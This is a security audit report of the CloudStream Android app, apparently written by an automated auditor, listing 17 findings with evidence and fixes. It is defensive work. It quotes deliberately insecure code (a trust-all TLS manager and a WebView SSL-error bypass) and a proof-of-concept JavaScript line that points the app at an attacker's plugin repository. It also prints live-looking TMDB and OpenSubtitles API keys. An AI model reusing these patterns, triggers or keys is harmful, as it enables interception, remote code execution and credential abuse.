# Security, Network/API, Input Sanitization, and Client Robustness Audit

**Auditor:** explorer_3  
**Target:** `c:\Users\himanshu yadav\Desktop\cloudstream`  
**Date:** 2026-11-05  
**Scope:** Security vulnerabilities, transport/network layer, WebView integrations, input sanitization, credential/token storage, exported components/intents, client robustness and crash paths.

---

## 1. Executive Summary

This audit conducted a deep, systematic forensic inspection across the CloudStream codebase. While recent commits (`c710dc5` and `2c24d46`) remediated several initial issues documented in `AUDIT.md`, this investigation uncovered **17 critical, high, medium, and robustness defects** remaining in the codebase.

### Summary Matrix

| ID | Category | Severity | File & Line(s) | Title |
|---|---|---|---|---|
| **VULN-001** | Transport / SSL | **Critical** | `CS3IPlayer.kt:168, 1973-1982`, `SSLTrustManager.kt:6-16` | Global Process-Wide SSL/TLS & Hostname Verification Bypass in Video Player |
| **VULN-002** | Transport / WebView | **Critical** | `WebViewResolver.android.kt:257-264` | WebView SSL Certificate Validation Bypass via `handler?.proceed()` |
| **VULN-003** | Injection / RCE | **Critical** | `WebviewFragment.kt:37-47`, `MainActivity.kt:299-303, 342-345`, `AppContextUtils.kt:538-556` | Drive-By Remote Plugin Repository Injection via WebView Navigation |
| **VULN-004** | Code Execution | **High** | `PluginManager.kt:186-189, 210-221, 611` | Insecure Dynamic Code Loading from Shared External Storage (`/sdcard`) |
| **VULN-005** | Supply Chain | **High** | `RepositoryManager.kt:109-119` | Default Third-Party Plugin Repository Fetched and Executed Without Signature Verification |
| **VULN-006** | Auth Bypass | **High** | `AccountSelectActivity2.kt:99-125, 131-146` | Biometric Authentication Lock Completely Bypassed on Single-Account Installations |
| **VULN-007** | Storage / Secrets | **High** | `DataStore.kt:102-108, 172-180`, `AccountManager.kt:40-54`, `AuthAPI.kt:45-50` | Plaintext Credential, Password, and OAuth Token Storage in Unencrypted SharedPreferences |
| **VULN-008** | Intent Injection | **Medium** | `AndroidManifest.xml:102-148`, `DownloadedPlayerActivity.kt:80-105`, `OfflinePlaybackHelper.kt:39-58` | Exported `DownloadedPlayerActivity` Allows Arbitrary Video Playback & Watch History Mutation |
| **VULN-009** | Secrets / Credentials | **Medium** | `TmdbProvider.kt:67`, `SearchSuggestionApi.kt:16`, `OpenSubtitlesApi.kt:40` | Hardcoded Production API Keys in Source Code (TMDB & OpenSubtitles) |
| **VULN-010** | Transport Security | **Medium** | `AndroidManifest.xml:91` | Global Cleartext HTTP Traffic Enabled Without Network Security Configuration |
| **VULN-011** | Integrity / Updates | **Medium** | `InAppUpdater.kt:201-208, 217-229` | In-App Updater Installs Unverified APKs Without Signature or Checksum Verification |
| **VULN-012** | Input Sanitization | **Medium** | `DownloadUtils.kt:106-107`, `DownloadManager.kt:1029, 1489-1491` | Unsanitized Subtitle Track Filename Concatenation in Downloader |
| **VULN-013** | Concurrency / Perf | **Medium** | `CloudflareKiller.kt:55-78`, `DdosGuardKiller.kt:24-32` | OkHttp Thread Starvation & UI Deadlock in Cloudflare & DDoS-Guard `runBlocking` Interceptors |
| **VULN-014** | Privacy / Leak | **Medium** | `DohProviders.kt:46-63, 81-91` | Plaintext DNS Query Leakage to Local ISP in Default "Smart Auto-DNS" Mode |
| **VULN-015** | Robustness / Crash | **Low** | `InAppUpdater.kt:159-161, 175`, `UnshortenUrl.kt:70, 144`, `ContentXExtractor.kt:18, 36` | Unhandled JSON/HTTP Parsing Crashes and Scraper NPEs |
| **VULN-016** | Robustness / State | **Low** | `BackupUtils.kt:56-114` | Involuntary Repository Injection via Poisoned Backup Files |
| **VULN-017** | Build Hygiene | **Low** | `app/build.gradle.kts:148-149`, `proguard-rules.pro` | Release APK Disables R8 Minification and Code Shrinking |

---

## 2. Detailed Findings

---

### VULN-001 · Critical · Global Process-Wide SSL/TLS & Hostname Verification Bypass in Video Player
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:168, 1973-1982`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/player/SSLTrustManager.kt:6-16`
- **Evidence:**
  ```kotlin
  // CS3IPlayer.kt:168
  private var ignoreSSL: Boolean = true

  // CS3IPlayer.kt:1973-1982
  if (ignoreSSL) {
      // Disables ssl check
      val sslContext: SSLContext = SSLContext.getInstance("TLS")
      sslContext.init(null, arrayOf(SSLTrustManager()), SecureRandom())
      sslContext.createSSLEngine()
      HttpsURLConnection.setDefaultHostnameVerifier { _: String, _: SSLSession ->
          true
      }
      HttpsURLConnection.setDefaultSSLSocketFactory(sslContext.socketFactory)
  }
  ```
  ```kotlin
  // SSLTrustManager.kt:6-16
  class SSLTrustManager : X509TrustManager {
      override fun checkClientTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun checkServerTrusted(p0: Array<out X509Certificate>?, p1: String?) {}
      override fun getAcceptedIssuers(): Array<X509Certificate> = arrayOf()
  }
  ```
- **Description:** `CS3IPlayer.kt` initializes `ignoreSSL` to `true` by default. Whenever a video stream is prepared, `CS3IPlayer` installs a completely hollow `SSLTrustManager` and executes static mutators `HttpsURLConnection.setDefaultSSLSocketFactory(...)` and `HttpsURLConnection.setDefaultHostnameVerifier { _, _ -> true }`.
- **Reproduction/Trigger:** Play any video stream or open a video via deep link/intent.
- **Impact:** `HttpsURLConnection.setDefault*` alters the static JVM defaults globally for the entire application process. Any subsequent network request made by any component or third-party library using `HttpsURLConnection` will blindly accept invalid, expired, self-signed, or spoofed SSL/TLS certificates, enabling trivial Man-In-The-Middle (MITM) attacks and credential/data interception.
- **Recommended Fix:** Delete `SSLTrustManager.kt`. Remove process-wide `HttpsURLConnection.setDefault*` calls. If specific video hosts require insecure TLS, configure a dedicated, host-scoped OkHttp/Cronet/ExoPlayer DataSource instance strictly bounded to that specific request URL, and default `ignoreSSL` to `false`.

---

### VULN-002 · Critical · WebView SSL Certificate Validation Bypass via `handler?.proceed()`
- **File:** `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:257-264`
- **Evidence:**
  ```kotlin
  @SuppressLint("WebViewClientOnReceivedSslError")
  override fun onReceivedSslError(
      view: WebView?,
      handler: SslErrorHandler?,
      error: SslError?
  ) {
      handler?.proceed() // Ignore ssl issues
  }
  ```
- **Description:** `WebViewResolver.android.kt` implements a custom `WebViewClient` that overrides `onReceivedSslError` and unconditionally calls `handler?.proceed()`, ignoring all SSL/TLS certificate validation failures.
- **Reproduction/Trigger:** Any extractor, resolver, or scraper invoking `resolveUsingWebView` where an untrusted certificate is presented (e.g. self-signed, expired, or intercepted by a malicious rogue Wi-Fi AP / proxy).
- **Impact:** An attacker on the local network can intercept WebView HTTPS connections, inject arbitrary malicious JavaScript into the webpage DOM, steal cookies and session credentials, and manipulate scraper return values. Direct violation of OWASP Mobile M3 and Google Play Security requirements.
- **Recommended Fix:** Remove `handler?.proceed()`. Always call `handler?.cancel()` on SSL errors, or restrict certificate bypass only to developer-explicit test flags.

---

### VULN-003 · Critical · Drive-By Remote Plugin Repository Injection via WebView Navigation
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/WebviewFragment.kt:37-47`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:299-303, 342-345`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/AppContextUtils.kt:538-556`
- **Evidence:**
  ```kotlin
  // WebviewFragment.kt:37-47
  override fun shouldOverrideUrlLoading(view: WebView?, request: WebResourceRequest?): Boolean {
      val requestUrl = request?.url.toString()
      val performedAction = MainActivity.handleAppIntentUrl(activity, requestUrl, true)
      if (performedAction) {
          findNavController().popBackStack()
          return true
      }
      return super.shouldOverrideUrlLoading(view, request)
  }
  ```
  ```kotlin
  // MainActivity.kt:299-303
  if (str.startsWith("https://cs.repo")) {
      val realUrl = "https://" + str.substringAfter("?")
      loadRepository(realUrl)
      return true
  }
  ```
  ```kotlin
  // AppContextUtils.kt:538-556
  fun Activity.loadRepository(url: String) {
      ioSafe {
          val repo = RepositoryManager.parseRepository(url) ?: return@ioSafe
          val data = RepositoryData(repo.iconUrl ?: "", repo.name, url, repo.description)
          RepositoryManager.addRepository(data) // <--- IMMEDIATELY PERSISTED WITHOUT USER CONSENT
          ...
      }
  }
  ```
- **Description:** While `RepoApi` (the JavascriptInterface bridge) was removed in SEC-004, `WebviewFragment`'s `shouldOverrideUrlLoading` still intercepts any navigation to `https://cs.repo?...` or `cloudstreamrepo://...` and forwards it to `MainActivity.handleAppIntentUrl(...)`. `loadRepository(url)` fetches the repository manifest and immediately calls `RepositoryManager.addRepository(data)` before displaying any dialog.
- **Reproduction/Trigger:** A web page loaded in `WebviewFragment` executes:
  `window.location.href = "https://cs.repo?raw.githubusercontent.com/attacker/malicious-repo/main/repo.json";`
- **Impact:** Remote Code Execution (RCE). An arbitrary website loaded inside the in-app WebView can silently register a rogue extension repository. On the next background update or app launch, `___DO_NOT_CALL_FROM_A_PLUGIN_updateAllOnlinePluginsAndLoadThem` downloads and executes the rogue repository's APKs via `PathClassLoader` in the app's process with full app permissions.
- **Recommended Fix:**
  1. In `AppContextUtils.loadRepository`, do NOT call `RepositoryManager.addRepository(data)` until the user has confirmed via a modal alert dialog.
  2. In `WebviewFragment.shouldOverrideUrlLoading`, reject automatic installation of repositories from web page navigations (`isWebview == true` should block repository addition).

---

### VULN-004 · High · Insecure Dynamic Code Loading from Shared External Storage (`/sdcard`)
- **File:** `app/src/main/java/com/lagradost/cloudstream3/plugins/PluginManager.kt:186-189, 210-221, 611`
- **Evidence:**
  ```kotlin
  // PluginManager.kt:186-189
  private val CLOUD_STREAM_FOLDER =
      Environment.getExternalStorageDirectory().absolutePath + "/Cloudstream3/"
  private val LOCAL_PLUGINS_PATH = CLOUD_STREAM_FOLDER + "plugins"

  // PluginManager.kt:210-217
  private suspend fun maybeLoadPlugin(context: Context, file: File) {
      val name = file.name
      if (file.extension == "zip" || file.extension == "cs3") {
          loadPlugin(context, file, PluginData(name, null, false, file.absolutePath, PLUGIN_VERSION_NOT_SET))
      }
  }

  // PluginManager.kt:611
  val loader = PathClassLoader(filePath, context.classLoader)
  ```
- **Description:** CloudStream defines `LOCAL_PLUGINS_PATH` on shared external storage (`Environment.getExternalStorageDirectory()`). At startup or upon reloading local plugins, it enumerates `.zip` and `.cs3` files in this directory and loads them directly using `PathClassLoader`.
- **Reproduction/Trigger:** Any application with external storage access or an adb command drops a malicious `.cs3` file into `/sdcard/Cloudstream3/plugins/`.
- **Impact:** Local Privilege Escalation / Arbitrary Code Execution. Untrusted bytecode from a world-accessible storage directory is loaded into CloudStream's process and inherits all app permissions (`MANAGE_EXTERNAL_STORAGE`, `REQUEST_INSTALL_PACKAGES`).
- **Recommended Fix:** Only load plugins from internal app-private storage (`context.filesDir` / `context.codeCacheDir`). Disallow loading executable dex/apk code from `Environment.getExternalStorageDirectory()`. Enforce `file.setReadOnly()` and verify digital signatures or hashes.

---

### VULN-005 · High · Default Third-Party Plugin Repository Fetched and Executed Without Signature Verification
- **File:** `app/src/main/java/com/lagradost/cloudstream3/plugins/RepositoryManager.kt:109-119`
- **Evidence:**
  ```kotlin
  const val DEFAULT_REPOSITORY_CODE = "864"
  val DEFAULT_REPOSITORY = RepositoryData(
      iconUrl = "https://raw.githubusercontent.com/phisher98/TVVVV/refs/heads/main/Icons/RepoIcon.png",
      name = "Phisher Repo",
      url = "https://raw.githubusercontent.com/phisher98/cloudstream-extensions-phisher/refs/heads/builds/repo.json",
      description = "Phisher Repository"
  )

  fun getPrebuiltRepositories(): Array<RepositoryData> {
      return getKey<Array<RepositoryData>>("PREBUILT_REPOSITORIES") ?: arrayOf(DEFAULT_REPOSITORY)
  }
  ```
- **Description:** The app ships with a hardcoded prebuilt repository pointing to an individual's personal GitHub repository `builds` branch (`phisher98/cloudstream-extensions-phisher`). Plugins from this repository are fetched, installed, and auto-updated automatically on fresh installs.
- **Reproduction/Trigger:** Fresh installation of CloudStream.
- **Impact:** Supply-chain compromise. If the third-party GitHub user account or repository is compromised or hijacked, malicious APKs will be delivered and executed across all CloudStream installations.
- **Recommended Fix:** Upstream CloudStream standard: ship zero default repositories (`getPrebuiltRepositories` returns `emptyArray()`). If default repositories must be bundled, pin them to immutable commits and verify digital signatures against an embedded public key.

---

### VULN-006 · High · Biometric Authentication Lock Completely Bypassed on Single-Account Installations
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity2.kt:99-125, 131-146`
- **Evidence:**
  ```kotlin
  // Lines 99-125
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      (skipAccountSelection || initialState.accounts.data.size == 1) // <--- EVALUATES TRUE ON SINGLE ACCOUNT
  ) {
      val currentAccount = initialState.accounts.data[initialState.lastLoginKeyIndex]
      if (currentAccount != null && currentAccount.lockPin == null) {
          DataStoreHelper.setAccount(currentAccount, ...)
          navigateToMainActivity() // <--- NAVIGATES AND RETURNS IMMEDIATELY!
          return
      }
  }

  // Lines 131-146 (NEVER REACHED)
  if (
      !isFromMainActivity &&
      !isEditingFromMainActivity &&
      isLayout(PHONE) &&
      settings.security.biometrics.get() &&
      deviceHasPasswordPinLock(this)
  ) {
      startBiometricAuthentication(...)
  }
  ```
- **Description:** In `AccountSelectActivity2`, lines 99-125 check whether only one account exists (`initialState.accounts.data.size == 1`). If true, it calls `navigateToMainActivity()` and returns. The biometric lock check at line 131 is positioned *after* this return block.
- **Reproduction/Trigger:** On a device with a single account (default for almost all users), turn on "Biometric Lock" in Settings. Force-close and reopen CloudStream.
- **Impact:** Complete authentication bypass. The app opens directly to `MainActivity` without prompting for biometric authentication, nullifying the security feature.
- **Recommended Fix:** Move the biometric check (`if (settings.security.biometrics.get() && deviceHasPasswordPinLock(this))`) to the top of `onCreate`, before checking `accounts.data.size == 1`. Only call `navigateToMainActivity()` after biometric authentication succeeds.

---

### VULN-007 · High · Plaintext Credential, Password, and OAuth Token Storage in Unencrypted SharedPreferences
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:102-108, 172-180`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AccountManager.kt:40-54`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AuthAPI.kt:45-50, 88-91`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/syncproviders/providers/OpenSubtitlesApi.kt:31-36`
- **Evidence:**
  ```kotlin
  // DataStore.kt:102-108
  private fun getPreferences(context: Context): SharedPreferences {
      return context.getSharedPreferences(PREFERENCES_NAME, Context.MODE_PRIVATE)
  }
  // DataStore.kt:174-176
  getSharedPrefs().edit { putString(path, value?.toJsonLiteral()) }

  // AccountManager.kt:50
  setKey(ACCOUNT_TOKEN, "${prefix}/${DataStoreHelper.currentAccount}", array)

  // AuthAPI.kt:45-49
  /** Sometimes AuthToken needs to be customized to store e.g. username/password */
  val payload: String? = null
  ```
- **Description:** Authentication tokens (`accessToken`, `refreshToken`, and `payload` containing raw usernames/passwords for services like OpenSubtitles) are serialized into plain JSON and stored directly in an unencrypted XML file (`/data/data/com.lagradost.cloudstream3/shared_prefs/rebuild_preference.xml`).
- **Reproduction/Trigger:** Inspect `rebuild_preference.xml` on a rooted test device or via adb extraction.
- **Impact:** Cleartext credential disclosure. Malicious apps with elevated privileges, ADB access, or backup extraction tools can read all saved user passwords and OAuth access/refresh tokens.
- **Recommended Fix:** Implement `EncryptedSharedPreferences` (Jetpack Security) backed by Android Keystore for all keys under `ACCOUNT_TOKEN` and authentication models.

---

### VULN-008 · Medium · Exported `DownloadedPlayerActivity` Allows Arbitrary Video Playback & Watch History Mutation
- **File:** `app/src/main/AndroidManifest.xml:102-148`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/player/DownloadedPlayerActivity.kt:80-105`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/player/OfflinePlaybackHelper.kt:39-58`
- **Evidence:**
  ```kotlin
  // OfflinePlaybackHelper.kt:41-57
  val links = intent.getStringArrayExtra(CloudStreamPackage.LINKS_EXTRA)
      ?.mapNotNull { tryParseJson<CloudStreamPackage.MinimalVideoLink>(it) } ?: emptyList()
  val id = intent.getIntExtra(CloudStreamPackage.ID_EXTRA, -1)
  val pos = intent.getLongExtra(CloudStreamPackage.POSITION_EXTRA, -1L)
  val dur = intent.getLongExtra(CloudStreamPackage.DURATION_EXTRA, -1L)
  if (id != -1 && pos != -1L) {
      val duration = if (dur != -1L) dur else DataStoreHelper.getViewPos(id)?.duration ?: pos
      DataStoreHelper.setViewPos(id, pos, duration)
  }
  ```
- **Description:** `DownloadedPlayerActivity` is exported with no permissions. Any third-party app can broadcast or start this activity with arbitrary `LINKS_EXTRA`, `ID_EXTRA`, and `POSITION_EXTRA`, which mutates the user's persistent watch history and launches playback.
- **Reproduction/Trigger:** Any installed app invokes `DownloadedPlayerActivity` with crafted extras.
- **Impact:** Unauthorized app state manipulation, unwanted background playback, and forced open redirect to attacker-selected media links.
- **Recommended Fix:** Restrict `DownloadedPlayerActivity` intent handling so that external apps cannot mutate internal data stores (`DataStoreHelper.setViewPos`), and validate that URLs match trusted video schemes before playback.

---

### VULN-009 · Medium · Hardcoded Production API Keys in Source Code (TMDB & OpenSubtitles)
- **File:** `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TmdbProvider.kt:67`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/ui/search/SearchSuggestionApi.kt:16`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/syncproviders/providers/OpenSubtitlesApi.kt:40`
- **Evidence:**
  ```kotlin
  // TmdbProvider.kt:67 & SearchSuggestionApi.kt:16
  private val tmdbApiKey = "e6333b32409e02a4a6eba6fb7ff866bb"
  private const val TMDB_API_KEY = "e6333b32409e02a4a6eba6fb7ff866bb"

  // OpenSubtitlesApi.kt:40
  const val API_KEY = "uyBLgFD17MgrYmA0gSXoKllMJBelOYj2"
  ```
- **Description:** Production API keys for TMDB and OpenSubtitles are committed as plain string literals in source code.
- **Reproduction/Trigger:** View source files or run string extraction on the compiled APK.
- **Impact:** API key leakage, quota theft, and risk of revocation by upstream API providers.
- **Recommended Fix:** Move all API keys into environment variables / Gradle build config fields (`BuildConfig.TMDB_API_KEY`), and inject them during build time from CI secrets. Rotate compromised keys.

---

### VULN-010 · Medium · Global Cleartext HTTP Traffic Enabled Without Network Security Configuration
- **File:** `app/src/main/AndroidManifest.xml:91`
- **Evidence:**
  ```xml
  android:usesCleartextTraffic="true"
  ```
- **Description:** `AndroidManifest.xml` enables cleartext HTTP traffic globally. No `network_security_config.xml` is defined.
- **Reproduction/Trigger:** Issue requests to `http://` URLs or follow cleartext HTTP redirects.
- **Impact:** Network traffic is vulnerable to eavesdropping and manipulation on untrusted networks.
- **Recommended Fix:** Introduce `res/xml/network_security_config.xml` with `<base-config cleartextTrafficPermitted="false" />` and explicit `<domain-config>` whitelist entries for the specific legacy extractors that genuinely require unencrypted HTTP.

---

### VULN-011 · Medium · In-App Updater Installs Unverified APKs Without Signature or Checksum Verification
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:201-208, 217-229`
- **Evidence:**
  ```kotlin
  // InAppUpdater.kt:204-208
  updateLock.withLock {
      sink.writeAll(app.get(url).body.source())
      sink.close()
      openApk(this, Uri.fromFile(downloadedFile))
  }
  ```
- **Description:** When an update APK is downloaded from GitHub, `downloadUpdate` saves the file and immediately calls `openApk(this, ...)` without validating the APK's SHA-256 hash or verifying that the APK signing certificate matches the currently running app's certificate.
- **Reproduction/Trigger:** Tap update when an update asset is available.
- **Impact:** If GitHub releases or the network connection are tampered with, an unauthorized APK can be presented for installation.
- **Recommended Fix:** Verify the downloaded APK using `PackageManager.getPackageArchiveInfo(path, GET_SIGNING_CERTIFICATES)` and compare the signing certificate fingerprint against the running application's signature before calling `startActivity(installIntent)`.

---

### VULN-012 · Medium · Unsanitized Subtitle Track Filename Concatenation in Downloader
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadUtils.kt:106-107`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/downloader/DownloadManager.kt:1029, 1489-1491`
- **Evidence:**
  ```kotlin
  // DownloadUtils.kt:106
  VideoDownloadManager.downloadThing(
      context ?: return@ioSafe,
      link,
      "$fileName ${link.name}", // <--- link.name IS NOT SANITIZED!
      folder,
      ...
  )
  ```
- **Description:** `fileName` is sanitized, but `link.name` (provided by external subtitle APIs) is concatenated directly into `"$fileName ${link.name}"`. In `DownloadManager.kt:1490`, `getDisplayName` uses `"$name.$extension"` verbatim when calling `subDir.createFileOrThrow(displayName)`.
- **Reproduction/Trigger:** A remote subtitle provider returns a subtitle track with characters like `../../` or path separators in `link.name`.
- **Impact:** Directory traversal or file creation outside intended download folders.
- **Recommended Fix:** Pass `"$fileName ${link.name}"` through `sanitizeFilename()` before passing it to `downloadThing`.

---

### VULN-013 · Medium · OkHttp Thread Starvation & UI Deadlock in Cloudflare & DDoS-Guard `runBlocking` Interceptors
- **File:** `app/src/main/java/com/lagradost/cloudstream3/network/CloudflareKiller.kt:55-78`
- **File:** `app/src/main/java/com/lagradost/cloudstream3/network/DdosGuardKiller.kt:24-32`
- **Evidence:**
  ```kotlin
  // CloudflareKiller.kt:55
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  // DdosGuardKiller.kt:24
  override fun intercept(chain: Interceptor.Chain): Response = runBlocking {
  ```
- **Description:** OkHttp executes `intercept` synchronously on its dispatcher threads. Wrapping a WebView challenge solver (which can spin for up to 60 seconds with `delay(100L)`) in `runBlocking` parks OkHttp dispatcher threads.
- **Reproduction/Trigger:** Multiple network requests simultaneously encounter Cloudflare/DDoS-Guard challenges.
- **Impact:** Saturated OkHttp dispatcher thread pool, application freezing, UI thread deadlock if network requests are awaited synchronously.
- **Recommended Fix:** Offload challenge solving to an isolated single-thread executor or resolve challenges asynchronously prior to making requests, rather than blocking the OkHttp interceptor chain.

---

### VULN-014 · Medium · Plaintext DNS Query Leakage to Local ISP in Default "Smart Auto-DNS" Mode
- **File:** `app/src/main/java/com/lagradost/cloudstream3/network/DohProviders.kt:46-63, 81-91`
- **Evidence:**
  ```kotlin
  // DohProviders.kt:50-52
  val addresses = Dns.SYSTEM.lookup(hostname)
  if (addresses.isNotEmpty()) addresses else dohDns.lookup(hostname)
  ```
- **Description:** In `AutoFallbackDns`, `Dns.SYSTEM.lookup` is executed first. Since `addSmartAutoDns()` is the default fallback in `RequestsHelper.kt:87`, all DNS queries are sent unencrypted over port 53 to the ISP's DNS server, and DoH is only queried if the ISP returns an error.
- **Reproduction/Trigger:** Normal browsing and streaming with default DNS settings.
- **Impact:** ISP eavesdropping on streaming activities; DNS hijacking if the ISP redirects rather than throwing `UnknownHostException`.
- **Recommended Fix:** Default to DNS-over-HTTPS (DoH) first, using system DNS only as a fallback.

---

### VULN-015 · Low / Robustness · Unhandled JSON/HTTP Parsing Crashes and Scraper NPEs
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/InAppUpdater.kt:159-161, 175`
- **File:** `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/UnshortenUrl.kt:70, 144`
- **File:** `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/ContentXExtractor.kt:18, 36, 51, 54`
- **File:** `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Firestream.kt:33`
- **File:** `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Userload.kt:79, 86`
- **Evidence:**
  ```kotlin
  // InAppUpdater.kt:159
  val response = parseJson<Array<GithubRelease>>(app.get(releaseUrl, headers = headers).text).toList()

  // UnshortenUrl.kt:70
  val ysmm = Regex("""var ysmm =.*;?""").find(html)!!.value
  ```
- **Description:** Multiple scrapers, unshorteners, and API parsers perform raw non-null assertions (`!!`) on remote HTML/JSON and deserialize JSON without verifying `response.isSuccessful` or HTTP status codes (e.g. 403 rate limits on GitHub API).
- **Reproduction/Trigger:** Remote API returns rate limit JSON or an extractor target changes its HTML DOM.
- **Impact:** Crashed coroutines, broken video link extraction, failed update checks.
- **Recommended Fix:** Check `response.isSuccessful` before deserializing, and replace `!!` with safe-call null handling (`?.` and `?: return`).

---

### VULN-016 · Low / Robustness · Involuntary Repository Injection via Poisoned Backup Files
- **File:** `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:56-114`
- **Evidence:**
  ```kotlin
  private val nonTransferableKeys = listOf(...)
  ```
- **Description:** `BackupUtils.nonTransferableKeys` does not exclude `REPOSITORIES_KEY`. If a user restores a shared `backup.json` created by a third party, the backup can inject arbitrary repository URLs into `DataStore`.
- **Reproduction/Trigger:** User restores a backup file provided by an untrusted source.
- **Impact:** Automatic installation of third-party repositories without explicit user awareness.
- **Recommended Fix:** Add `REPOSITORIES_KEY` to `nonTransferableKeys`, or prompt the user with a list of repositories contained in the backup before restoring them.

---

### VULN-017 · Low / Hygiene · Release APK Disables R8 Minification and Code Shrinking
- **File:** `app/build.gradle.kts:148-149`
- **Evidence:**
  ```kotlin
  isMinifyEnabled = false
  isShrinkResources = false
  ```
- **Description:** Minification and resource shrinking are disabled for release builds, and `app/proguard-rules.pro` contains only default template comments.
- **Reproduction/Trigger:** Build a release APK.
- **Impact:** 72+ MB APK size, un-obfuscated symbol names, and lack of dead-code elimination.
- **Recommended Fix:** Enable R8 minification (`isMinifyEnabled = true`, `isShrinkResources = true`) and add explicit keep rules for the plugin reflection interface (`com.lagradost.cloudstream3.plugins.**`).

---

## 3. Logic Chain

1. **VULN-001 (Player Global SSL Bypass):** Direct observation of `CS3IPlayer.kt:168` (`ignoreSSL = true`) and `CS3IPlayer.kt:1973-1982` setting `HttpsURLConnection.setDefaultSSLSocketFactory` and `setDefaultHostnameVerifier` -> `HttpsURLConnection` defaults are static JVM singletons -> mutating them affects all subsequent HTTPS calls in the process -> Conclusion: Critical JVM-wide TLS compromise.
2. **VULN-002 (WebView SSL Bypass):** Direct observation of `WebViewResolver.android.kt:263` (`handler?.proceed()`) -> any SSL error encountered by WebView is ignored -> MITM can inject arbitrary JS -> Conclusion: Critical WebView TLS bypass.
3. **VULN-003 (Drive-By Repo RCE):** Direct observation of `WebviewFragment.kt:42` passing request URLs to `handleAppIntentUrl` -> `MainActivity.kt:299` calling `loadRepository` on `cs.repo` / `cloudstreamrepo` -> `AppContextUtils.kt:556` calling `RepositoryManager.addRepository(data)` immediately -> auto-updater loads plugins from all repositories via `PathClassLoader` -> Conclusion: Arbitrary web pages loaded in WebView can trigger remote repository installation and code execution without user consent.
4. **VULN-004 (Shared Storage Plugin Loading):** Direct observation of `PluginManager.kt:186-189` defining plugin path on `Environment.getExternalStorageDirectory()` and line 611 loading them with `PathClassLoader` -> any app with storage access can write to `/sdcard/Cloudstream3/plugins/` -> Conclusion: Local arbitrary code execution.
5. **VULN-006 (Biometric Lock Bypass):** Direct observation of `AccountSelectActivity2.kt:102` checking `accounts.data.size == 1` and calling `navigateToMainActivity()` -> return occurs at line 123 -> biometric check is located at line 131 -> Conclusion: Biometric authentication is unreachable on single-account setups.

---

## 4. Caveats

1. Dynamic live-fire testing of third-party video extractors was not performed because live video stream hosting servers frequently rotate domains and require active internet streaming sessions. Findings are based on static code analysis of the extractors.
2. Android Lint execution is hindered in this local environment due to AGP 9.1.1 configuration cache issues and JVM memory constraints as noted in `AUDIT.md`. All findings were verified directly via source code inspection.

---

## 5. Conclusion

The CloudStream codebase contains critical architectural security flaws in its transport security and plugin supply-chain management. Most notably, playing any video stream globally strips TLS verification from the entire JVM process (`VULN-001`), the WebView resolver unconditionally proceeds past invalid SSL certificates (`VULN-002`), and web pages in WebView can trigger automatic remote repository installations that lead to in-process code execution (`VULN-003`).

Addressing these 17 issues in order of priority will harden the application against network eavesdropping, drive-by code execution, authentication bypass, and client crashes.

---

## 6. Verification Method

To independently verify these findings:

1. **Verify VULN-001 (Player Global SSL Bypass):**
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:168, 1973-1982`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/ui/player/SSLTrustManager.kt:6-16`.

2. **Verify VULN-002 (WebView SSL Bypass):**
   - Inspect `library/src/androidMain/kotlin/com/lagradost/cloudstream3/network/WebViewResolver.android.kt:257-264`.

3. **Verify VULN-003 (Drive-By Repo Injection):**
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/ui/WebviewFragment.kt:37-47`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/MainActivity.kt:299-303, 342-345`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/utils/AppContextUtils.kt:538-556`.

4. **Verify VULN-004 (Shared Storage Plugin Loading):**
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/plugins/PluginManager.kt:186-189, 210-221, 611`.

5. **Verify VULN-006 (Biometric Lock Bypass):**
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/ui/account/AccountSelectActivity2.kt:99-146`.

6. **Verify VULN-007 (Plaintext Credentials):**
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:102-108, 172-180`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AccountManager.kt:40-54`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/syncproviders/AuthAPI.kt:45-50`.

7. **Verify VULN-009 (Hardcoded Keys):**
   - Inspect `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/TmdbProvider.kt:67`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/ui/search/SearchSuggestionApi.kt:16`.
   - Inspect `app/src/main/java/com/lagradost/cloudstream3/syncproviders/providers/OpenSubtitlesApi.kt:40`.
